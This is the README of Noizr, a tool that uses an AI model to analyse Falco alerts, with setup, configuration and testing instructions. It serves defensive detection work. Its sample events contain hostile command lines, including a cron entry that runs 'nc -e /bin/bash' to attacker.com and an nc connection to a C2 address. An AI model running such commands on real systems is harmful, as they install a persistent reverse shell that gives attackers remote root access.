# Noizr - Universal SOC AI Plugin

Noizr is a modular, scalable system for processing security events from Falco and other security tools. It uses AI to analyze and correlate events, identifying real threats and providing detailed summaries and recommendations. Its web console shows every alert with the AI's reasoning, the state of Falco in all your clusters, and lets you turn false positives into Falco rule exceptions. It also shows what runs in your clusters: containers, their processes, the CVEs in their images and the alerts about them, in one place.

## Architecture Overview

Noizr runs once, in one cluster. Every cluster with Falco, including that one, gets a small agent.

```
 Each cluster                       The cluster noizr runs in
┌──────────────────────┐           ┌───────────────────────────────────────────────┐
│ Falco ───── alerts ──┼──────────▶│ Receiver ──▶ Redis ──▶ Processor ──▶ OpenAI   │
│   ▲                  │           │    ▲           │                              │
│   │ exceptions       │           │    │           ├──▶ Forwarder ──▶ your webhook│
│ Falco operator       │           │    │           │                              │
│   ▲                  │           │    │           └──▶ Console  ◀── your browser │
│ Agent ◀── exceptions ┼──────────▶│────┘                                          │
│       ─── state ─────│           │                                               │
│   ▲                  │           │                                               │
│ Trivy Operator       │           │                                               │
└──────────────────────┘           └───────────────────────────────────────────────┘
```

### Data Flow

1. Falco sends its alerts to the Receiver, with the name and token of its cluster
2. The Receiver masks credentials in the alert and stores it in a Redis Stream
3. The Processor groups the alerts of a workload or machine and asks the AI whether they are a threat
4. Every result goes to the alert history, which the Console shows. Threats at or above `min_confidence_score` also go to the Forwarder
5. The Forwarder sends them to an external system, such as a SIEM
6. The Agent reports the running containers, the CVEs that Trivy Operator found in their images and, if you switch it on, all running processes. The Processor adds the CVEs to each alert and gives them to the AI, and the Console shows everything per container
7. You mark an alert as a false positive in the Console and approve an exception. The agents fetch it and roll it out through the Falco operator

## Docker Images

Noizr provides separate Docker images for each component, following microservices best practices:

- **`ghcr.io/noizr/noizr-receiver`** - Event Receiver service
- **`ghcr.io/noizr/noizr-processor`** - AI Event Processor service  
- **`ghcr.io/noizr/noizr-forwarder`** - Alert Forwarder service
- **`ghcr.io/noizr/noizr-console`** - Web console
- **`ghcr.io/noizr/noizr-agent`** - Agent that runs next to Falco

Each image contains only the necessary binary and runtime dependencies, providing:
- Smaller attack surface
- Faster deployments
- Independent scaling
- Better resource utilization

## Components

### Event Receiver

The Event Receiver provides a webhook API for receiving security events from various sources.

- HTTP service that listens on a configurable port
- Currently supports Falco events at `/api/events/falco`
- Accepts only senders with a cluster name and its token, as HTTP basic authentication. Falco can only send them in the URL: `http://<cluster>:<token>@<receiver>/api/events/falco`
- Masks passwords, tokens and keys it recognizes in the output and the output fields. This is done by pattern, so an unusual format can slip through
- Serves the agents at `/api/agent/sync`
- Stores events in Redis Streams for processing
- Includes health check endpoint at `/health`

Example Falco event JSON structure:
```json
{
  "output": "Suspicious process spawned in container (user=root command=sh container=webapp)",
  "priority": "Warning",
  "rule": "Launch Privileged Shell",
  "source": "container",
  "time": "2023-11-10T14:53:12.345Z",
  "output_fields": {
    "user.name": "root",
    "proc.cmdline": "sh -c echo 'hello'",
    "container.id": "61616161",
    "container.name": "webapp"
  }
}
```

### Redis Event Store

Redis Streams are used as the central event store, providing:

- Time-ordered event storage
- Efficient retrieval of events within a time window
- Persistence for events that are waiting or in progress

Key Redis structures used:
- `noizr:events:raw` - Stream of raw security events that are not handled yet
- `noizr:enriched_events` - List of enriched events waiting for the forwarder. Without a forwarder it keeps the newest 1000
- `noizr:enriched_events:forwarding` - Enriched events being delivered
- `noizr:alerts` and `noizr:alert:<id>` - Alert history, limited by `history`
- `noizr:exceptions` - Rule exceptions
- `noizr:cluster:<name>:containers`, `:images`, `:image_summaries` and `:processes` - What runs in a cluster now. This is replaced with every report, not kept as history
- `noizr:clusters`, `noizr:cluster:<name>` and `noizr:cluster_tokens` - Clusters. Tokens are stored as hashes

### Event Processor

The AI-powered Event Processor analyzes security events to identify threats:

- Groups events by cluster and workload, or by machine if they don't come from a container, and analyzes a group once it has been idle for 60 seconds, has collected for 5 minutes, or holds 100 events
- Uses OpenAI's GPT models to analyze events (extensible to other AI providers)
- Counts repeats: the same event is sent to the AI once, with its count. If it comes back within `repeat_window_minutes`, it is added to the earlier alert without another AI call or notification
- Holds back events the AI judges benign, and threats below `min_confidence_score`. They stay visible in the Console
- Keeps events in Redis until they are handled, so an OpenAI outage or a restart delays alerts but does not lose them
- Passes on events the AI cannot analyze with a confidence of 0 and a severity taken from the Falco priority
- Runs as a single instance, because events are correlated in memory
- Adds the known CVEs of the container's image to the alert and tells the AI about them: first those in the programs that alerted, then the most urgent others
- Enriches events with summaries, severity ratings, and remediation recommendations

The AI analysis uses a specialized prompt that instructs the model to:
1. Analyze security events for patterns indicating real threats
2. Determine a severity level (Low, Medium, High, Critical)
3. Provide a concise summary of the threat
4. Recommend mitigation actions
5. Assign a confidence score to the analysis

Example of an enriched event. The webhook receives this, with more fields such as `cluster`, `workload`, `namespace`, `nodes`, `rules`, `eventCount` and `reasoning`:
```json
{
  "id": "b78a4d2e1c06f952",
  "originalEvents": [
    {
      "output": "Suspicious process spawned in container (user=root command=sh container=webapp)",
      "priority": "Warning",
      "rule": "Launch Privileged Shell",
      "source": "container",
      "time": "2023-11-10T14:53:12.345Z",
      "output_fields": {
        "user.name": "root",
        "proc.cmdline": "sh -c echo 'hello'",
        "container.id": "61616161",
        "container.name": "webapp"
      }
    },
    {
      "output": "File created below /etc by untrusted program (user=root command=sh file=/etc/cron.d/backdoor)",
      "priority": "Critical",
      "rule": "File Created Below /etc",
      "source": "container",
      "time": "2023-11-10T14:53:14.456Z",
      "output_fields": {
        "user.name": "root",
        "proc.cmdline": "sh -c echo '* * * * * root /bin/nc -e /bin/bash attacker.com 4444' > /etc/cron.d/backdoor",
        "container.id": "61616161",
        "container.name": "webapp",
        "fd.name": "/etc/cron.d/backdoor"
      }
    }
  ],
  "summary": "Possible container compromise and persistence mechanism via cron job backdoor",
  "severity": "Critical",
  "recommendation": "Immediately isolate the container, investigate the source of the compromise, verify image integrity, and review container privileges",
  "createdAt": "2023-11-10T14:54:00.123Z",
  "confidenceScore": 0.95
}
```

### Alert Forwarder

The Alert Forwarder delivers processed alerts to external systems:

- Takes enriched events from the Redis list
- Forwards enriched events to a configurable webhook endpoint
- Provides authentication via bearer tokens
- Retries with exponential backoff, then puts the event back in the queue. A webhook may receive the same event twice, so use its `id` to spot repeats
- Can be disabled if not needed
- Sends its own JSON, or with `forwarder.format: ocsf` a Detection Finding of the [Open Cybersecurity Schema Framework](https://schema.ocsf.io) 1.8.0, for a SIEM or data lake that reads it. The processes and their container are its `evidences`, the CVEs its `vulnerabilities`

### Console

The Console is a web interface with seven pages:

- **Overview**: how many events and CVEs came in, what is left of them, and the most urgent risks
- **Risks**: findings that belong together as one entry, the most urgent first. Each shows how the cluster, workload, program, CVEs and alerts are connected, and what to do
- **Map**: everything behind the current risks in one picture. Select a box to see only what it is connected to
- **Alerts**: what the AI found and why, with the original events. You confirm an alert, resolve it or mark it as a false positive. The alerts the AI held back have their own tab, so that you can check its judgment
- **Runtime**: every container and machine with its open alerts, processes and CVEs. Those with the worst alerts and CVEs come first. Search for a CVE to see where it runs
- **Rules**: the exceptions and the rules that alert most
- **Clusters**: Falco's version and state on every node, the installed rules files, plugins and settings, and the agent of each cluster

You choose the cluster at the top, for all pages that depend on it. Users sign in with a name and password from the configuration. All users have the same rights.

#### How noizr finds risks

There are two kinds. Both come from what noizr stores anyway, without another AI call:

- **Something happened.** All alerts about a container or machine that wait for a review or were confirmed are one risk. It is as severe as its worst alert, and one step more if a program in it has a critical CVE. It ends when you resolve the alerts or mark them as false positives
- **Something could happen.** A running program with critical CVEs is one risk of high severity, however many workloads and clusters run that image. It ends when the program no longer runs with these CVEs. This needs `processes.enabled`, see below

What to keep in mind:

- Noizr does not know who can reach a program, so it does not judge whether someone can exploit a CVE
- High and lower CVEs are no risk by themselves. The Runtime page lists them
- What to do comes from the AI for alerts. Advice about updates is derived from the scan
- The risks can be up to ten seconds old

### Agent

The agent runs in every cluster with Falco. Every 30 seconds it reports the state of Falco to the Receiver and fetches the approved exceptions. Every minute it reports the running containers and new scan results of Trivy Operator. It only makes outgoing connections. Without the Falco operator it can report the Falco pods, but not apply exceptions.

## Containers, Processes and CVEs

**CVEs** come from [Trivy Operator](https://github.com/aquasecurity/trivy-operator). Noizr has no scanner of its own. Install it in every cluster:

```bash
helm repo add aqua https://aquasecurity.github.io/helm-charts/
helm upgrade --install trivy-operator aqua/trivy-operator \
  --namespace trivy-system --create-namespace \
  --set trivy.additionalVulnerabilityReportFields="Target\,Class\,PackagePath"
```

The last setting lets noizr find out which CVEs are in a running program instead of a library or tool nobody uses. The rest works without it. Do not use Trivy 0.69.4 to 0.69.6, which were [compromised](https://github.com/aquasecurity/trivy/security/advisories/GHSA-69fq-xp46-6x23).

**Processes** from alerts are always shown. To see all running ones, in containers and directly on the machines, set `agent.processes.enabled: true`, or `processes.enabled: true` for the chart `noizr-agent`. This runs one more pod on every node, as root, in the machine's process namespace and with the capability `SYS_PTRACE`. It only reads `/proc`. In a namespace that enforces Pod Security Standards, it needs the level `privileged`. Command lines are masked like events before they leave the node.

What to keep in mind:

- A CVE counts as being in a program if the scanner names the program's file, or if the package of the operating system is called like the program. CVEs in the libraries it loads are listed for the image, but not for the program
- If Trivy gives no severity but a CVSS score, noizr derives the severity from the score. Its numbers can therefore be higher than Trivy's
- Trivy Operator scans images, so programs installed directly on a machine have no CVEs
- An alert keeps the CVEs that were known when it was raised. If the image was scanned later, the Console fills them in while the container still runs that image
- Processes are read once a minute, so short ones are only seen if Falco reports them

## Tuning Falco Rules

1. Mark an alert as a false positive. Noizr suggests an exception from its events, for example "ignore `Terminal shell in container` if the image is `acme/backup` and the process is `bash`". You can edit it and choose the clusters
2. Noizr shows which earlier events the exception would have hidden
3. Nothing changes in Falco until you approve it. Then the agents write the exceptions of their cluster to one `Rulesfile` called `noizr-tuning`

Safeguards:

- An exception goes only to clusters where its rule has alerted, because Falco refuses a rules file that changes a rule it doesn't have
- If Falco cannot load the new exceptions, noizr takes back those that changed since the last good state and tells you on the Rules page. Falco keeps running with the earlier rules meanwhile. If its pods crash after a change, the agent goes back to the last good state
- Turning an exception off removes it from all clusters

The resources of the Falco operator are still `v1alpha1`, so a new version of it can require an update of noizr.

## Setup and Deployment

### Prerequisites

- Kubernetes cluster
- Helm 3+
- Docker (for building and local development)
- OpenAI API key (or other AI provider credentials)
- The [Falco operator](https://falco.org/docs/setup/operator/), for rule exceptions and to let noizr install Falco
- Redis (standalone or cluster)

### Detailed Installation with Helm

1. Clone the repository:
   ```bash
   git clone https://github.com/noizr/noizr.git
   cd noizr
   ```

2. Create a values file with your configuration:
   ```bash
   cat > values-custom.yaml << EOF
   config:
     openai:
       api_key: "your-openai-api-key"  # or existingSecret: a secret with the key "api-key"
       model: "gpt-6-luna"

   processor:
     correlationTimeframeMinutes: 5
     minConfidenceScore: 0.7
     idleProcessingThresholdSeconds: 60

   forwarder:
     enabled: true
     url: "https://your-webhook-endpoint.com"
     authToken: "your-webhook-auth-token"
     retryCount: 3

   receiver:
     replicaCount: 2
     service:
       type: ClusterIP  # Change to LoadBalancer if needed for external access
   
   redis:
     enabled: true  # Set to false if using an external Redis instance
     auth:
       password: "your-secure-redis-password"  # Leave empty for auto-generated
     master:
       persistence:
         size: 8Gi
   EOF
   ```

3. Install with Helm:
   ```bash
   helm dependency update ./deployments/helm
   helm install noizr ./deployments/helm -f values-custom.yaml
   ```

4. Verify the installation:
   ```bash
   kubectl get pods -l app.kubernetes.io/instance=noizr
   ```

5. Open the console at http://localhost:8080 and sign in as `admin`:
   ```bash
   kubectl get secret noizr-credentials -o jsonpath='{.data.admin-password}' | base64 -d; echo
   kubectl port-forward svc/noizr-console 8080:80
   ```

The chart generates the admin password and the token of the local cluster on the first install and keeps them on upgrades. Tools that only render the chart, such as Argo CD, cannot do that: set `credentials.existingSecret` there.

### Connecting Falco

**With the Falco operator (recommended).** Install the operator, then let noizr install Falco with its default rules and the right output:

```bash
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm upgrade --install falco-operator falcosecurity/falco-operator \
  --namespace falco-operator --create-namespace --wait

helm upgrade noizr ./deployments/helm -f values-custom.yaml --set agent.falco.create=true
```

If the operator already manages your Falco, leave out `agent.falco.create` and set only its output, as below. The agent finds Falco in any namespace.

**With an existing Falco.** Set these values in `falco.yaml`, a `Config` of the operator or, below `falco`, the Falco chart:

```yaml
json_output: true
json_include_output_property: true
json_include_output_fields_property: true
json_include_tags_property: true
http_output:
  enabled: true
  url: "http://local:<token>@noizr-receiver.<namespace>:8080/api/events/falco"
```

The token is in the secret `noizr-credentials` as `cluster-token`:

```bash
kubectl get secret noizr-credentials -o jsonpath='{.data.cluster-token}' | base64 -d; echo
```

So that alerts always name the process and its container, also add this to an existing Falco:

```yaml
append_output:
- suggested_output: true
- match:
    source: syscall
  extra_fields: [proc.name, proc.exepath, proc.cmdline, proc.pid, proc.pname, "proc.aname[2]", "proc.aname[3]",
    user.name, user.uid, container.id, container.image.repository, container.image.tag]
```

### Adding More Clusters

1. Make the Receiver reachable for the other clusters, for example with `receiver.ingress`. Use HTTPS, because the clusters send their token with every request. The ingress exposes only `/api`
2. Click **Add a cluster** on the Clusters page. It shows the commands to run in the new cluster, with its token. They install the chart in `deployments/helm-agent`

If the Receiver's certificate comes from a private authority, put that in a secret as `ca.crt` and set `server.caSecret`.

### Exposing the Console

Set `console.ingress` and `console.secureCookies: true`. Serve it only over HTTPS and only to your team: it shows security events and can silence Falco rules.

### Uninstalling

`helm uninstall` does not remove the `Rulesfile` `noizr-tuning`, so Falco keeps its exceptions. To drop them too:

```bash
kubectl delete rulesfile noizr-tuning --namespace <namespace of Falco>
```

### Using External Redis

If you're using an existing Redis instance:

1. Update your values file:
   ```yaml
   redis:
     enabled: false  # Disable built-in Redis
   
   config:
     redis:
       address: "your-redis-host:6379"
       password: "your-redis-password"
       db: 0
   ```

2. Ensure your Redis instance is configured with:
   - Persistence enabled (AOF or RDB)
   - Enough memory for your expected event volume
   - Network access from your Kubernetes cluster

### Docker Build and Push

There is one image per component, selected with `--target`:

```bash
for c in receiver processor forwarder console agent; do
  docker build -f deployments/docker/Dockerfile --target $c -t your-registry.com/your-org/noizr-$c:dev .
  docker push your-registry.com/your-org/noizr-$c:dev
done

# Update Helm values to use your images
cat > values-image.yaml << EOF
receiver:
  image:
    repository: your-registry.com/your-org/noizr-receiver
    tag: dev

processor:
  image:
    repository: your-registry.com/your-org/noizr-processor
    tag: dev

forwarder:
  image:
    repository: your-registry.com/your-org/noizr-forwarder
    tag: dev

console:
  image:
    repository: your-registry.com/your-org/noizr-console
    tag: dev

agent:
  image:
    repository: your-registry.com/your-org/noizr-agent
    tag: dev
EOF

# Apply the updated image values
helm upgrade noizr ./deployments/helm -f values-custom.yaml -f values-image.yaml
```

## Configuration

Noizr is configured via a YAML configuration file and environment variables, with the following key options:

### Server Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `server.port` | HTTP server port | 8080 |

### Receiver Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `receiver.local_cluster` | Name of the cluster noizr runs in | "local" |
| `receiver.local_token` | Its token. Also read from `NOIZR_LOCAL_TOKEN` | "" |
| `receiver.allow_anonymous` | Accept events without a token, as from the local cluster | false |

### Console Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `console.users` | Lower-case user names and their passwords. `NOIZR_CONSOLE_ADMIN_PASSWORD` sets the user `admin` | {} |
| `console.session_hours` | Hours until a user has to sign in again | 12 |
| `console.secure_cookies` | Send the session cookie only over HTTPS | false |
| `history.max_alerts` | Number of alerts to keep | 5000 |
| `history.retention_days` | Days to keep an alert | 30 |

### Agent Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `agent.server_url` | Address of the Receiver | "" |
| `agent.cluster` | Name of this cluster | "" |
| `agent.token` | Token of this cluster. Also read from `NOIZR_AGENT_TOKEN` | "" |
| `agent.ca_file` | Certificate authority of the Receiver, if it is not a public one | "" |
| `agent.interval` | Time between two reports | "30s" |
| `agent.node` | Report the processes of this machine, and nothing else. Also read from `NOIZR_AGENT_NODE` | "" |
| `agent.proc_path` | Where the machine's `/proc` is | "/proc" |

### Redis Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `redis.address` | Redis server address | "localhost:6379" |
| `redis.password` | Redis password | "" |
| `redis.db` | Redis database index | 0 |

### OpenAI Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `openai.api_key` | OpenAI API key | "" |
| `openai.base_url` | Address of an OpenAI-compatible server | *OpenAI* |
| `openai.model` | Model to use | "gpt-6-luna" |
| `openai.reasoning_effort` | Reasoning effort. Leave empty for models without reasoning | "low" for the default model |
| `openai.temperature` | Model temperature (randomness), used when `reasoning_effort` is empty or "none" | 0.1 |
| `openai.max_tokens` | Maximum tokens in one response, including reasoning | 4096 |
| `openai.timeout` | Time limit for one request | "60s" |
| `openai.system_prompt` | Custom system prompt | *Built-in default* |

### Forwarder Configuration

| Parameter | Description | Default |
|-----------|-------------|---------|
| `forwarder.enabled` | Enable the forwarder | false |
| `forwarder.url` | Webhook URL | "https://example.com/webhook" |
| `forwarder.auth_token` | Authentication token | "" |
| `forwarder.retry_count` | Number of retries | 3 |
| `forwarder.format` | "noizr", or "ocsf" for the Open Cybersecurity Schema Framework | "noizr" |

### Processor Settings

| Parameter | Description | Default |
|-----------|-------------|---------|
| `processor_settings.correlation_timeframe_minutes` | Event correlation window | 5 |
| `processor_settings.min_confidence_score` | Minimum confidence threshold | 0.7 |
| `processor_settings.idle_processing_threshold_seconds` | Flush batch if no events arrive for this many seconds | 60 |
| `processor_settings.repeat_window_minutes` | Add repeats of analyzed events to the earlier alert for this long. 0 turns it off | 60 |

## Development

### Project Structure

```
/
├── cmd/
│   ├── receiver/       # Webhook receiver service
│   ├── processor/      # AI processor service
│   ├── forwarder/      # Alert forwarder service
│   ├── console/        # Web console and its API
│   ├── agent/          # Agent next to Falco
├── pkg/
│   ├── models/         # Shared data models
│   ├── store/          # Store implementation (Redis)
│   ├── ai/             # AI client implementations
│   ├── redact/         # Masking of credentials
│   ├── tuning/         # Falco rule exceptions
│   ├── fleet/          # What agents and the receiver exchange about Falco
│   ├── inventory/      # Containers, processes and CVEs
│   ├── ocsf/           # Alerts as OCSF findings
│   ├── config/         # Configuration
│   ├── logger/         # Logging utilities
├── deployments/
│   ├── helm/           # Helm chart
│   ├── helm-agent/     # Helm chart of the agent, for further clusters
│   ├── docker/         # Dockerfiles
├── README.md
└── go.mod
```

### Local Development

For local development:

1. Start Redis locally:
   ```bash
   docker run -d -p 6379:6379 --name noizr-redis redis:alpine
   ```

2. Create a local config file:
   ```bash
   cat > config.yaml << EOF
   server:
     port: 8080
   receiver:
     local_token: "dev-token"
   console:
     users:
       admin: "admin"
   redis:
     address: "localhost:6379"
     password: ""
     db: 0
   openai:
     api_key: "your-openai-api-key"
     model: "gpt-6-luna"
   processor_settings:
     correlation_timeframe_minutes: 5
     min_confidence_score: 0.7
     idle_processing_threshold_seconds: 60
   forwarder:
     enabled: false
   EOF
   ```

3. Run the services (each in a separate terminal):
   ```bash
   # Run the receiver
   go run ./cmd/receiver --config config.yaml --log-level debug
   
   # Run the processor
   go run ./cmd/processor --port 8081 --config config.yaml --log-level debug
   
   # Run the forwarder if needed
   go run ./cmd/forwarder --port 8082 --config config.yaml --log-level debug

   # Run the console, on http://localhost:8083
   go run ./cmd/console --port 8083 --config config.yaml --log-level debug
   ```

### Testing

Run the tests with:

```bash
go test ./...

# Run with coverage
go test -cover ./...

# Generate coverage report
go test -coverprofile=coverage.out ./...
go tool cover -html=coverage.out
```

## Example: Sending and Testing Events

### Sending a Falco Event

To test the system, you can send a sample Falco event:

```bash
curl -X POST http://localhost:8080/api/events/falco \
  -u local:dev-token \
  -H "Content-Type: application/json" \
  -d '{
    "output": "Suspicious outbound connection to C2 server (user=root command=nc ip=203.0.113.100)",
    "priority": "Critical",
    "rule": "Outbound Connection to C2 Server",
    "source": "syscall",
    "output_fields": {
      "user.name": "root",
      "proc.cmdline": "nc 203.0.113.100 4444",
      "fd.sip": "10.0.0.2",
      "fd.dip": "203.0.113.100",
      "fd.dport": 4444
    }
  }'
```

### Testing the Full Pipeline

To test the entire pipeline, including the AI processing and forwarding:

1. Set up a test webhook receiver (e.g., using Webhook.site or RequestBin)
2. Configure the forwarder to send to your test endpoint:
   ```yaml
   forwarder:
     enabled: true
     url: "https://webhook.site/your-unique-id"
     auth_token: ""
   ```
3. Send several related security events
4. Check the processor logs to see the AI analysis
5. Verify the enriched event is received at your test webhook endpoint

## Monitoring and Operations

### Prometheus Metrics

Every component serves Prometheus metrics on `/metrics` and its health on `/health`. With the Prometheus Operator, set `monitoring.enabled` to create a PodMonitor. The metrics include:

- Event processing rates and latencies
- AI analysis times
- Error counts
- Queue sizes
- AI tokens used

### Logging

Noizr uses structured JSON logging with configurable levels:
- `debug` - Detailed debugging information
- `info` - General operational information
- `warn` - Warning conditions
- `error` - Error conditions

Logs can be collected using standard Kubernetes logging tools like Fluentd, Logstash, or the ELK stack.

### Resource Requirements

Recommended resource allocations:

| Component | CPU | Memory |
|-----------|-----|--------|
| Receiver | 0.5-1 cores | 512MB-1GB |
| Processor | 1-2 cores | 1-2GB |
| Forwarder | 0.5 cores | 512MB |
| Redis | 1-2 cores | 2-4GB |

For high-volume environments, scale the receiver horizontally and increase Redis resources.

### Backup and Recovery

To back up the system:
1. Set up Redis persistence (AOF and RDB)
2. Regularly back up Redis data
3. Store configuration securely

To restore:
1. Deploy Noizr components
2. Restore Redis data
3. Apply saved configuration

## Troubleshooting

### Common Issues

#### Event Receiver Issues

**Problem**: Events are refused with HTTP 401
- Put the cluster name and its token in the URL: `http://<cluster>:<token>@...`

**Problem**: Events are not being received
- Verify network connectivity to the receiver
- Check for HTTP status codes in the logs
- Ensure the receiver service is running (`kubectl get pods`)

**Problem**: Events are received but not stored
- Check Redis connectivity in receiver logs
- Verify Redis authentication settings

#### Processor Issues

**Problem**: Events are not being processed
- Check if the processor is running (`kubectl get pods`)
- Look for errors in the processor logs
- Verify OpenAI API key is valid
- Check if the correlation timeframe is too short

**Problem**: AI analysis is too slow
- Lower `openai.reasoning_effort`, or use a faster model

#### Forwarder Issues

**Problem**: Processed events are not being forwarded
- Verify the forwarder is enabled in the configuration
- Check the target webhook URL is accessible
- Look for retry errors in the forwarder logs

#### Agent and Exception Issues

**Problem**: A cluster shows "The agent is not reporting"
- Look at the logs of the agent in that cluster. It names the address and the reason

**Problem**: Containers are "Not scanned"
- Check that Trivy Operator runs and that `kubectl get vulnerabilityreports -A` lists the image. A first scan of a cluster can take a while

**Problem**: An exception was taken back
- The Rules page shows why. Correct the exception and approve it again

### Debugging

You can check the Redis store directly to debug issues:

```bash
# Get a shell in the Redis pod
kubectl exec -it noizr-redis-master-0 -- redis-cli

# List raw events in the stream
XRANGE noizr:events:raw - +   # only events that are not handled yet

# Check enriched events waiting for the forwarder
LRANGE noizr:enriched_events 0 -1
```

## Extending Noizr

### Adding New Event Sources

To add support for new event sources:

1. Create a new endpoint in the Event Receiver `cmd/receiver/main.go`:
   ```go
   router.HandleFunc("/api/events/new-source", func(w http.ResponseWriter, r *http.Request) {
       var event models.NewSourceEvent
       
       decoder := json.NewDecoder(r.Body)
       if err := decoder.Decode(&event); err != nil {
           // Handle error
       }
       
       // Process and store the event
   }).Methods("POST")
   ```

2. Define appropriate data models in `pkg/models/event.go`:
   ```go
   // NewSourceEvent represents events from the new source
   type NewSourceEvent struct {
       // Define fields
   }
   ```

3. Add parsing logic for the new event format

### Implementing Additional AI Providers

To add support for alternative AI providers:

1. Create a new package in `pkg/ai/` (e.g., `pkg/ai/azureopenai/`)
2. Implement the `ai.Provider` interface:
   ```go
   package azureopenai

   // Implementation of the Provider interface
   type Provider struct {
       // Provider-specific fields
   }
   
   func New(config ...) ai.Provider {
       // Initialize provider
   }
   
   // Implement required interface methods
   func (p *Provider) AnalyzeEvents(ctx context.Context, events []models.FalcoEvent) (*models.Verdict, error) {
       // Provider-specific implementation
   }
   
   func (p *Provider) Close() error {
       // Cleanup logic
   }
   ```

3. Add configuration options in `pkg/config/config.go`
4. Update the processor to use the new provider

## Performance Optimization

### Handling High Event Volumes

For high-volume environments:

1. Scale the receiver horizontally:
   ```bash
   kubectl scale deployment noizr-receiver --replicas=5
   ```

2. Optimize Redis:
   - Use Redis Cluster for horizontal scaling
   - Configure appropriate maxmemory settings
   - Set up proper eviction policies

3. Process events in batches:
   - Raise `processor_settings.idle_processing_threshold_seconds` to group more events per request
   - Implement batch processing to reduce API calls

### Reducing AI Costs

To optimize AI usage and costs:

1. Use pre-filtering to reduce events sent to AI
2. Implement caching for similar event patterns
3. Consider using less expensive models for initial screening
4. Use token optimization techniques in your prompts

## Future Roadmap

Planned enhancements for Noizr:

1. **Additional Event Sources**
   - Support for CloudTrail logs
   - Support for Wazuh events
   - Generic webhook adapter for custom sources

2. **Enhanced AI Capabilities**
   - Local model support (e.g., llama.cpp)
   - Hybrid approach using rules + AI
   - Fine-tuning for specific security domains

3. **Console**
   - Single sign-on and roles
   - Threat timeline

4. **Advanced Correlation**
   - Cross-source event correlation
   - Persistent threat tracking
   - Attack chain reconstruction

## License

This project is licensed under the Apache License, Version 2.0 - see the LICENSE file for details.

## Contributing

Contributions are welcome! Please feel free to submit a Pull Request.

## Support

For support, please open an issue on the GitHub repository or contact the maintainers.

## Testing with Simulated Attacks

Noizr includes a test script that simulates a complete attack sequence to demonstrate the system's correlation and analysis capabilities.

### Using the Attack Simulation Script

The `test-attack-sequence.sh` script sends a sequence of six Falco events that represent different stages of a container escape and data exfiltration attack:

1. **Initial Access**: Shell spawned in a container
2. **Reconnaissance**: Sensitive file access
3. **Privilege Escalation**: Adding CAP_SYS_ADMIN capability
4. **Container Escape**: Mount operation from inside container
5. **Data Exfiltration**: Outbound connection to C2 server
6. **Persistence**: Cron job creation

#### Prerequisites

Before running the test script, ensure:

1. Redis is running:
   ```bash
   make dev-env
   ```

2. The receiver component is running:
   ```bash
   ./bin/receiver --config ./my-config.yaml --log-level debug
   ```

3. The processor component is running:
   ```bash
   ./bin/processor --port 8081 --config ./my-config.yaml --log-level debug
   ```

#### Running the Test

Execute the script:

```bash
./test-attack-sequence.sh
```

The script will send each event with a 7-second delay between them, showing the progress and status of each request.

#### Expected Results

Watch the processor's output to see:

1. Each event being processed individually
2. Events being correlated as part of the same attack sequence
3. AI analysis detecting the attack pattern
4. A comprehensive security event with:
   - Detailed attack summary
   - Severity assessment
   - Recommended actions
   - Confidence score

#### Customizing the Test

You can modify the script to adjust:

- The delay between events (DELAY_BETWEEN_EVENTS variable)
- The API endpoint (API_ENDPOINT variable)
- The details of individual events to test different scenarios

This test script is valuable for demonstrating Noizr's capabilities, testing your configuration, and understanding how the system processes attack sequences.

## Quick-start

```bash
# compile all binaries
make build

# start the receiver & processor (debug for extra logs)
./bin/receiver  --config my-config.yaml --log-level debug &
./bin/processor --port 8081 --config my-config.yaml --log-level debug &

# start the forwarder **only if `forwarder.enabled: true`**
./bin/forwarder --port 8082 --config my-config.yaml --log-level info &

# start the web console on http://localhost:8083
./bin/console --port 8083 --config my-config.yaml &
```

## Runtime architecture

The processor will flush a workload batch when:

* the correlation-window (`correlation_timeframe_minutes`) is reached **or**
* no new events for `idle_processing_threshold_seconds`.

Idle checks run every second and include both "idle time" and "total time"
in the debug log line:  
`IDLE CHECK: Workload … idle for 45s (threshold: 60s) | total 2m15s | events: 12`

## Kubernetes Deployment

### Install Noizr

```bash
# Install Noizr with custom values
helm dependency update ./deployments/helm 
helm upgrade --install noizr -n noizr --create-namespace ./deployments/helm -f values-custom.yaml
```

### Install Falco with Noizr Integration

See [Connecting Falco](#connecting-falco).

### Deploy Falco Event Generator

To test the system with realistic security events, deploy the Falco event generator:

```bash
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update

# wait for the noizr deployment to be ready
kubectl wait --for=condition=ready pod -l app.kubernetes.io/instance=noizr -n noizr

helm upgrade --install eg falcosecurity/event-generator \
  --namespace noizr --create-namespace \
  --set config.command=run \
  --set config.loop=false \
  --set-string config.sleep="0s" \
  --set-string config.actions='syscall.(RunShellUntrusted|ChangeThreadNamespace|ReadSensitiveFileUntrusted|WriteBelowBinaryDir|NetcatRemoteCodeExecutionInContainer|InterpretedProcsOutboundNetworkActivity|SetSetuidOrSetgidBit|ScheduleCronJobs|RemoveBulkDataFromDisk|ModifyShellConfigurationFile)$'
```

This command deploys the event generator to:
- Generate a variety of security events that will trigger Falco rules
- Run each action once (non-looping)
- Execute actions without delay between them
- Focus on common attack patterns like untrusted shells, namespace changes, sensitive file access, and more

You should see events flowing from Falco to Noizr within seconds of deployment.

## Configuration reference (`my-config.yaml`)

```yaml
server:
  port: 8080

receiver:
  local_token: "<token for Falco>"

console:
  users:
    admin: "<password>"

redis:
  address: "localhost:6379"
  password: ""
  db: 0

openai:
  api_key: "<your-key>"
  model: "gpt-6-luna"
  reasoning_effort: "low"
  max_tokens: 4096
  # system_prompt: "optional custom prompt"

# Forward every enriched event as JSON to an external HTTP endpoint.
# The forwarder binary must be running and `enabled` set to true.
forwarder:
  enabled: true
  url: "https://webhook.site/<id>"
  auth_token: ""           # optional Bearer token
  retry_count: 3           # exponential back-off retries on failure

processor_settings:
  correlation_timeframe_minutes: 5   # batch window
  min_confidence_score: 0.7
  idle_processing_threshold_seconds: 60  # flush early if idle
```

## New / renamed keys

| Key | Default | Description |
|-----|---------|-------------|
| `forwarder.enabled` | `false` | Start the forwarder and send webhook requests |
| `forwarder.auth_token` | `""` | Added *Authorization: Bearer* header |
| `forwarder.retry_count` | `3` | Times a failed POST is retried with back-off |
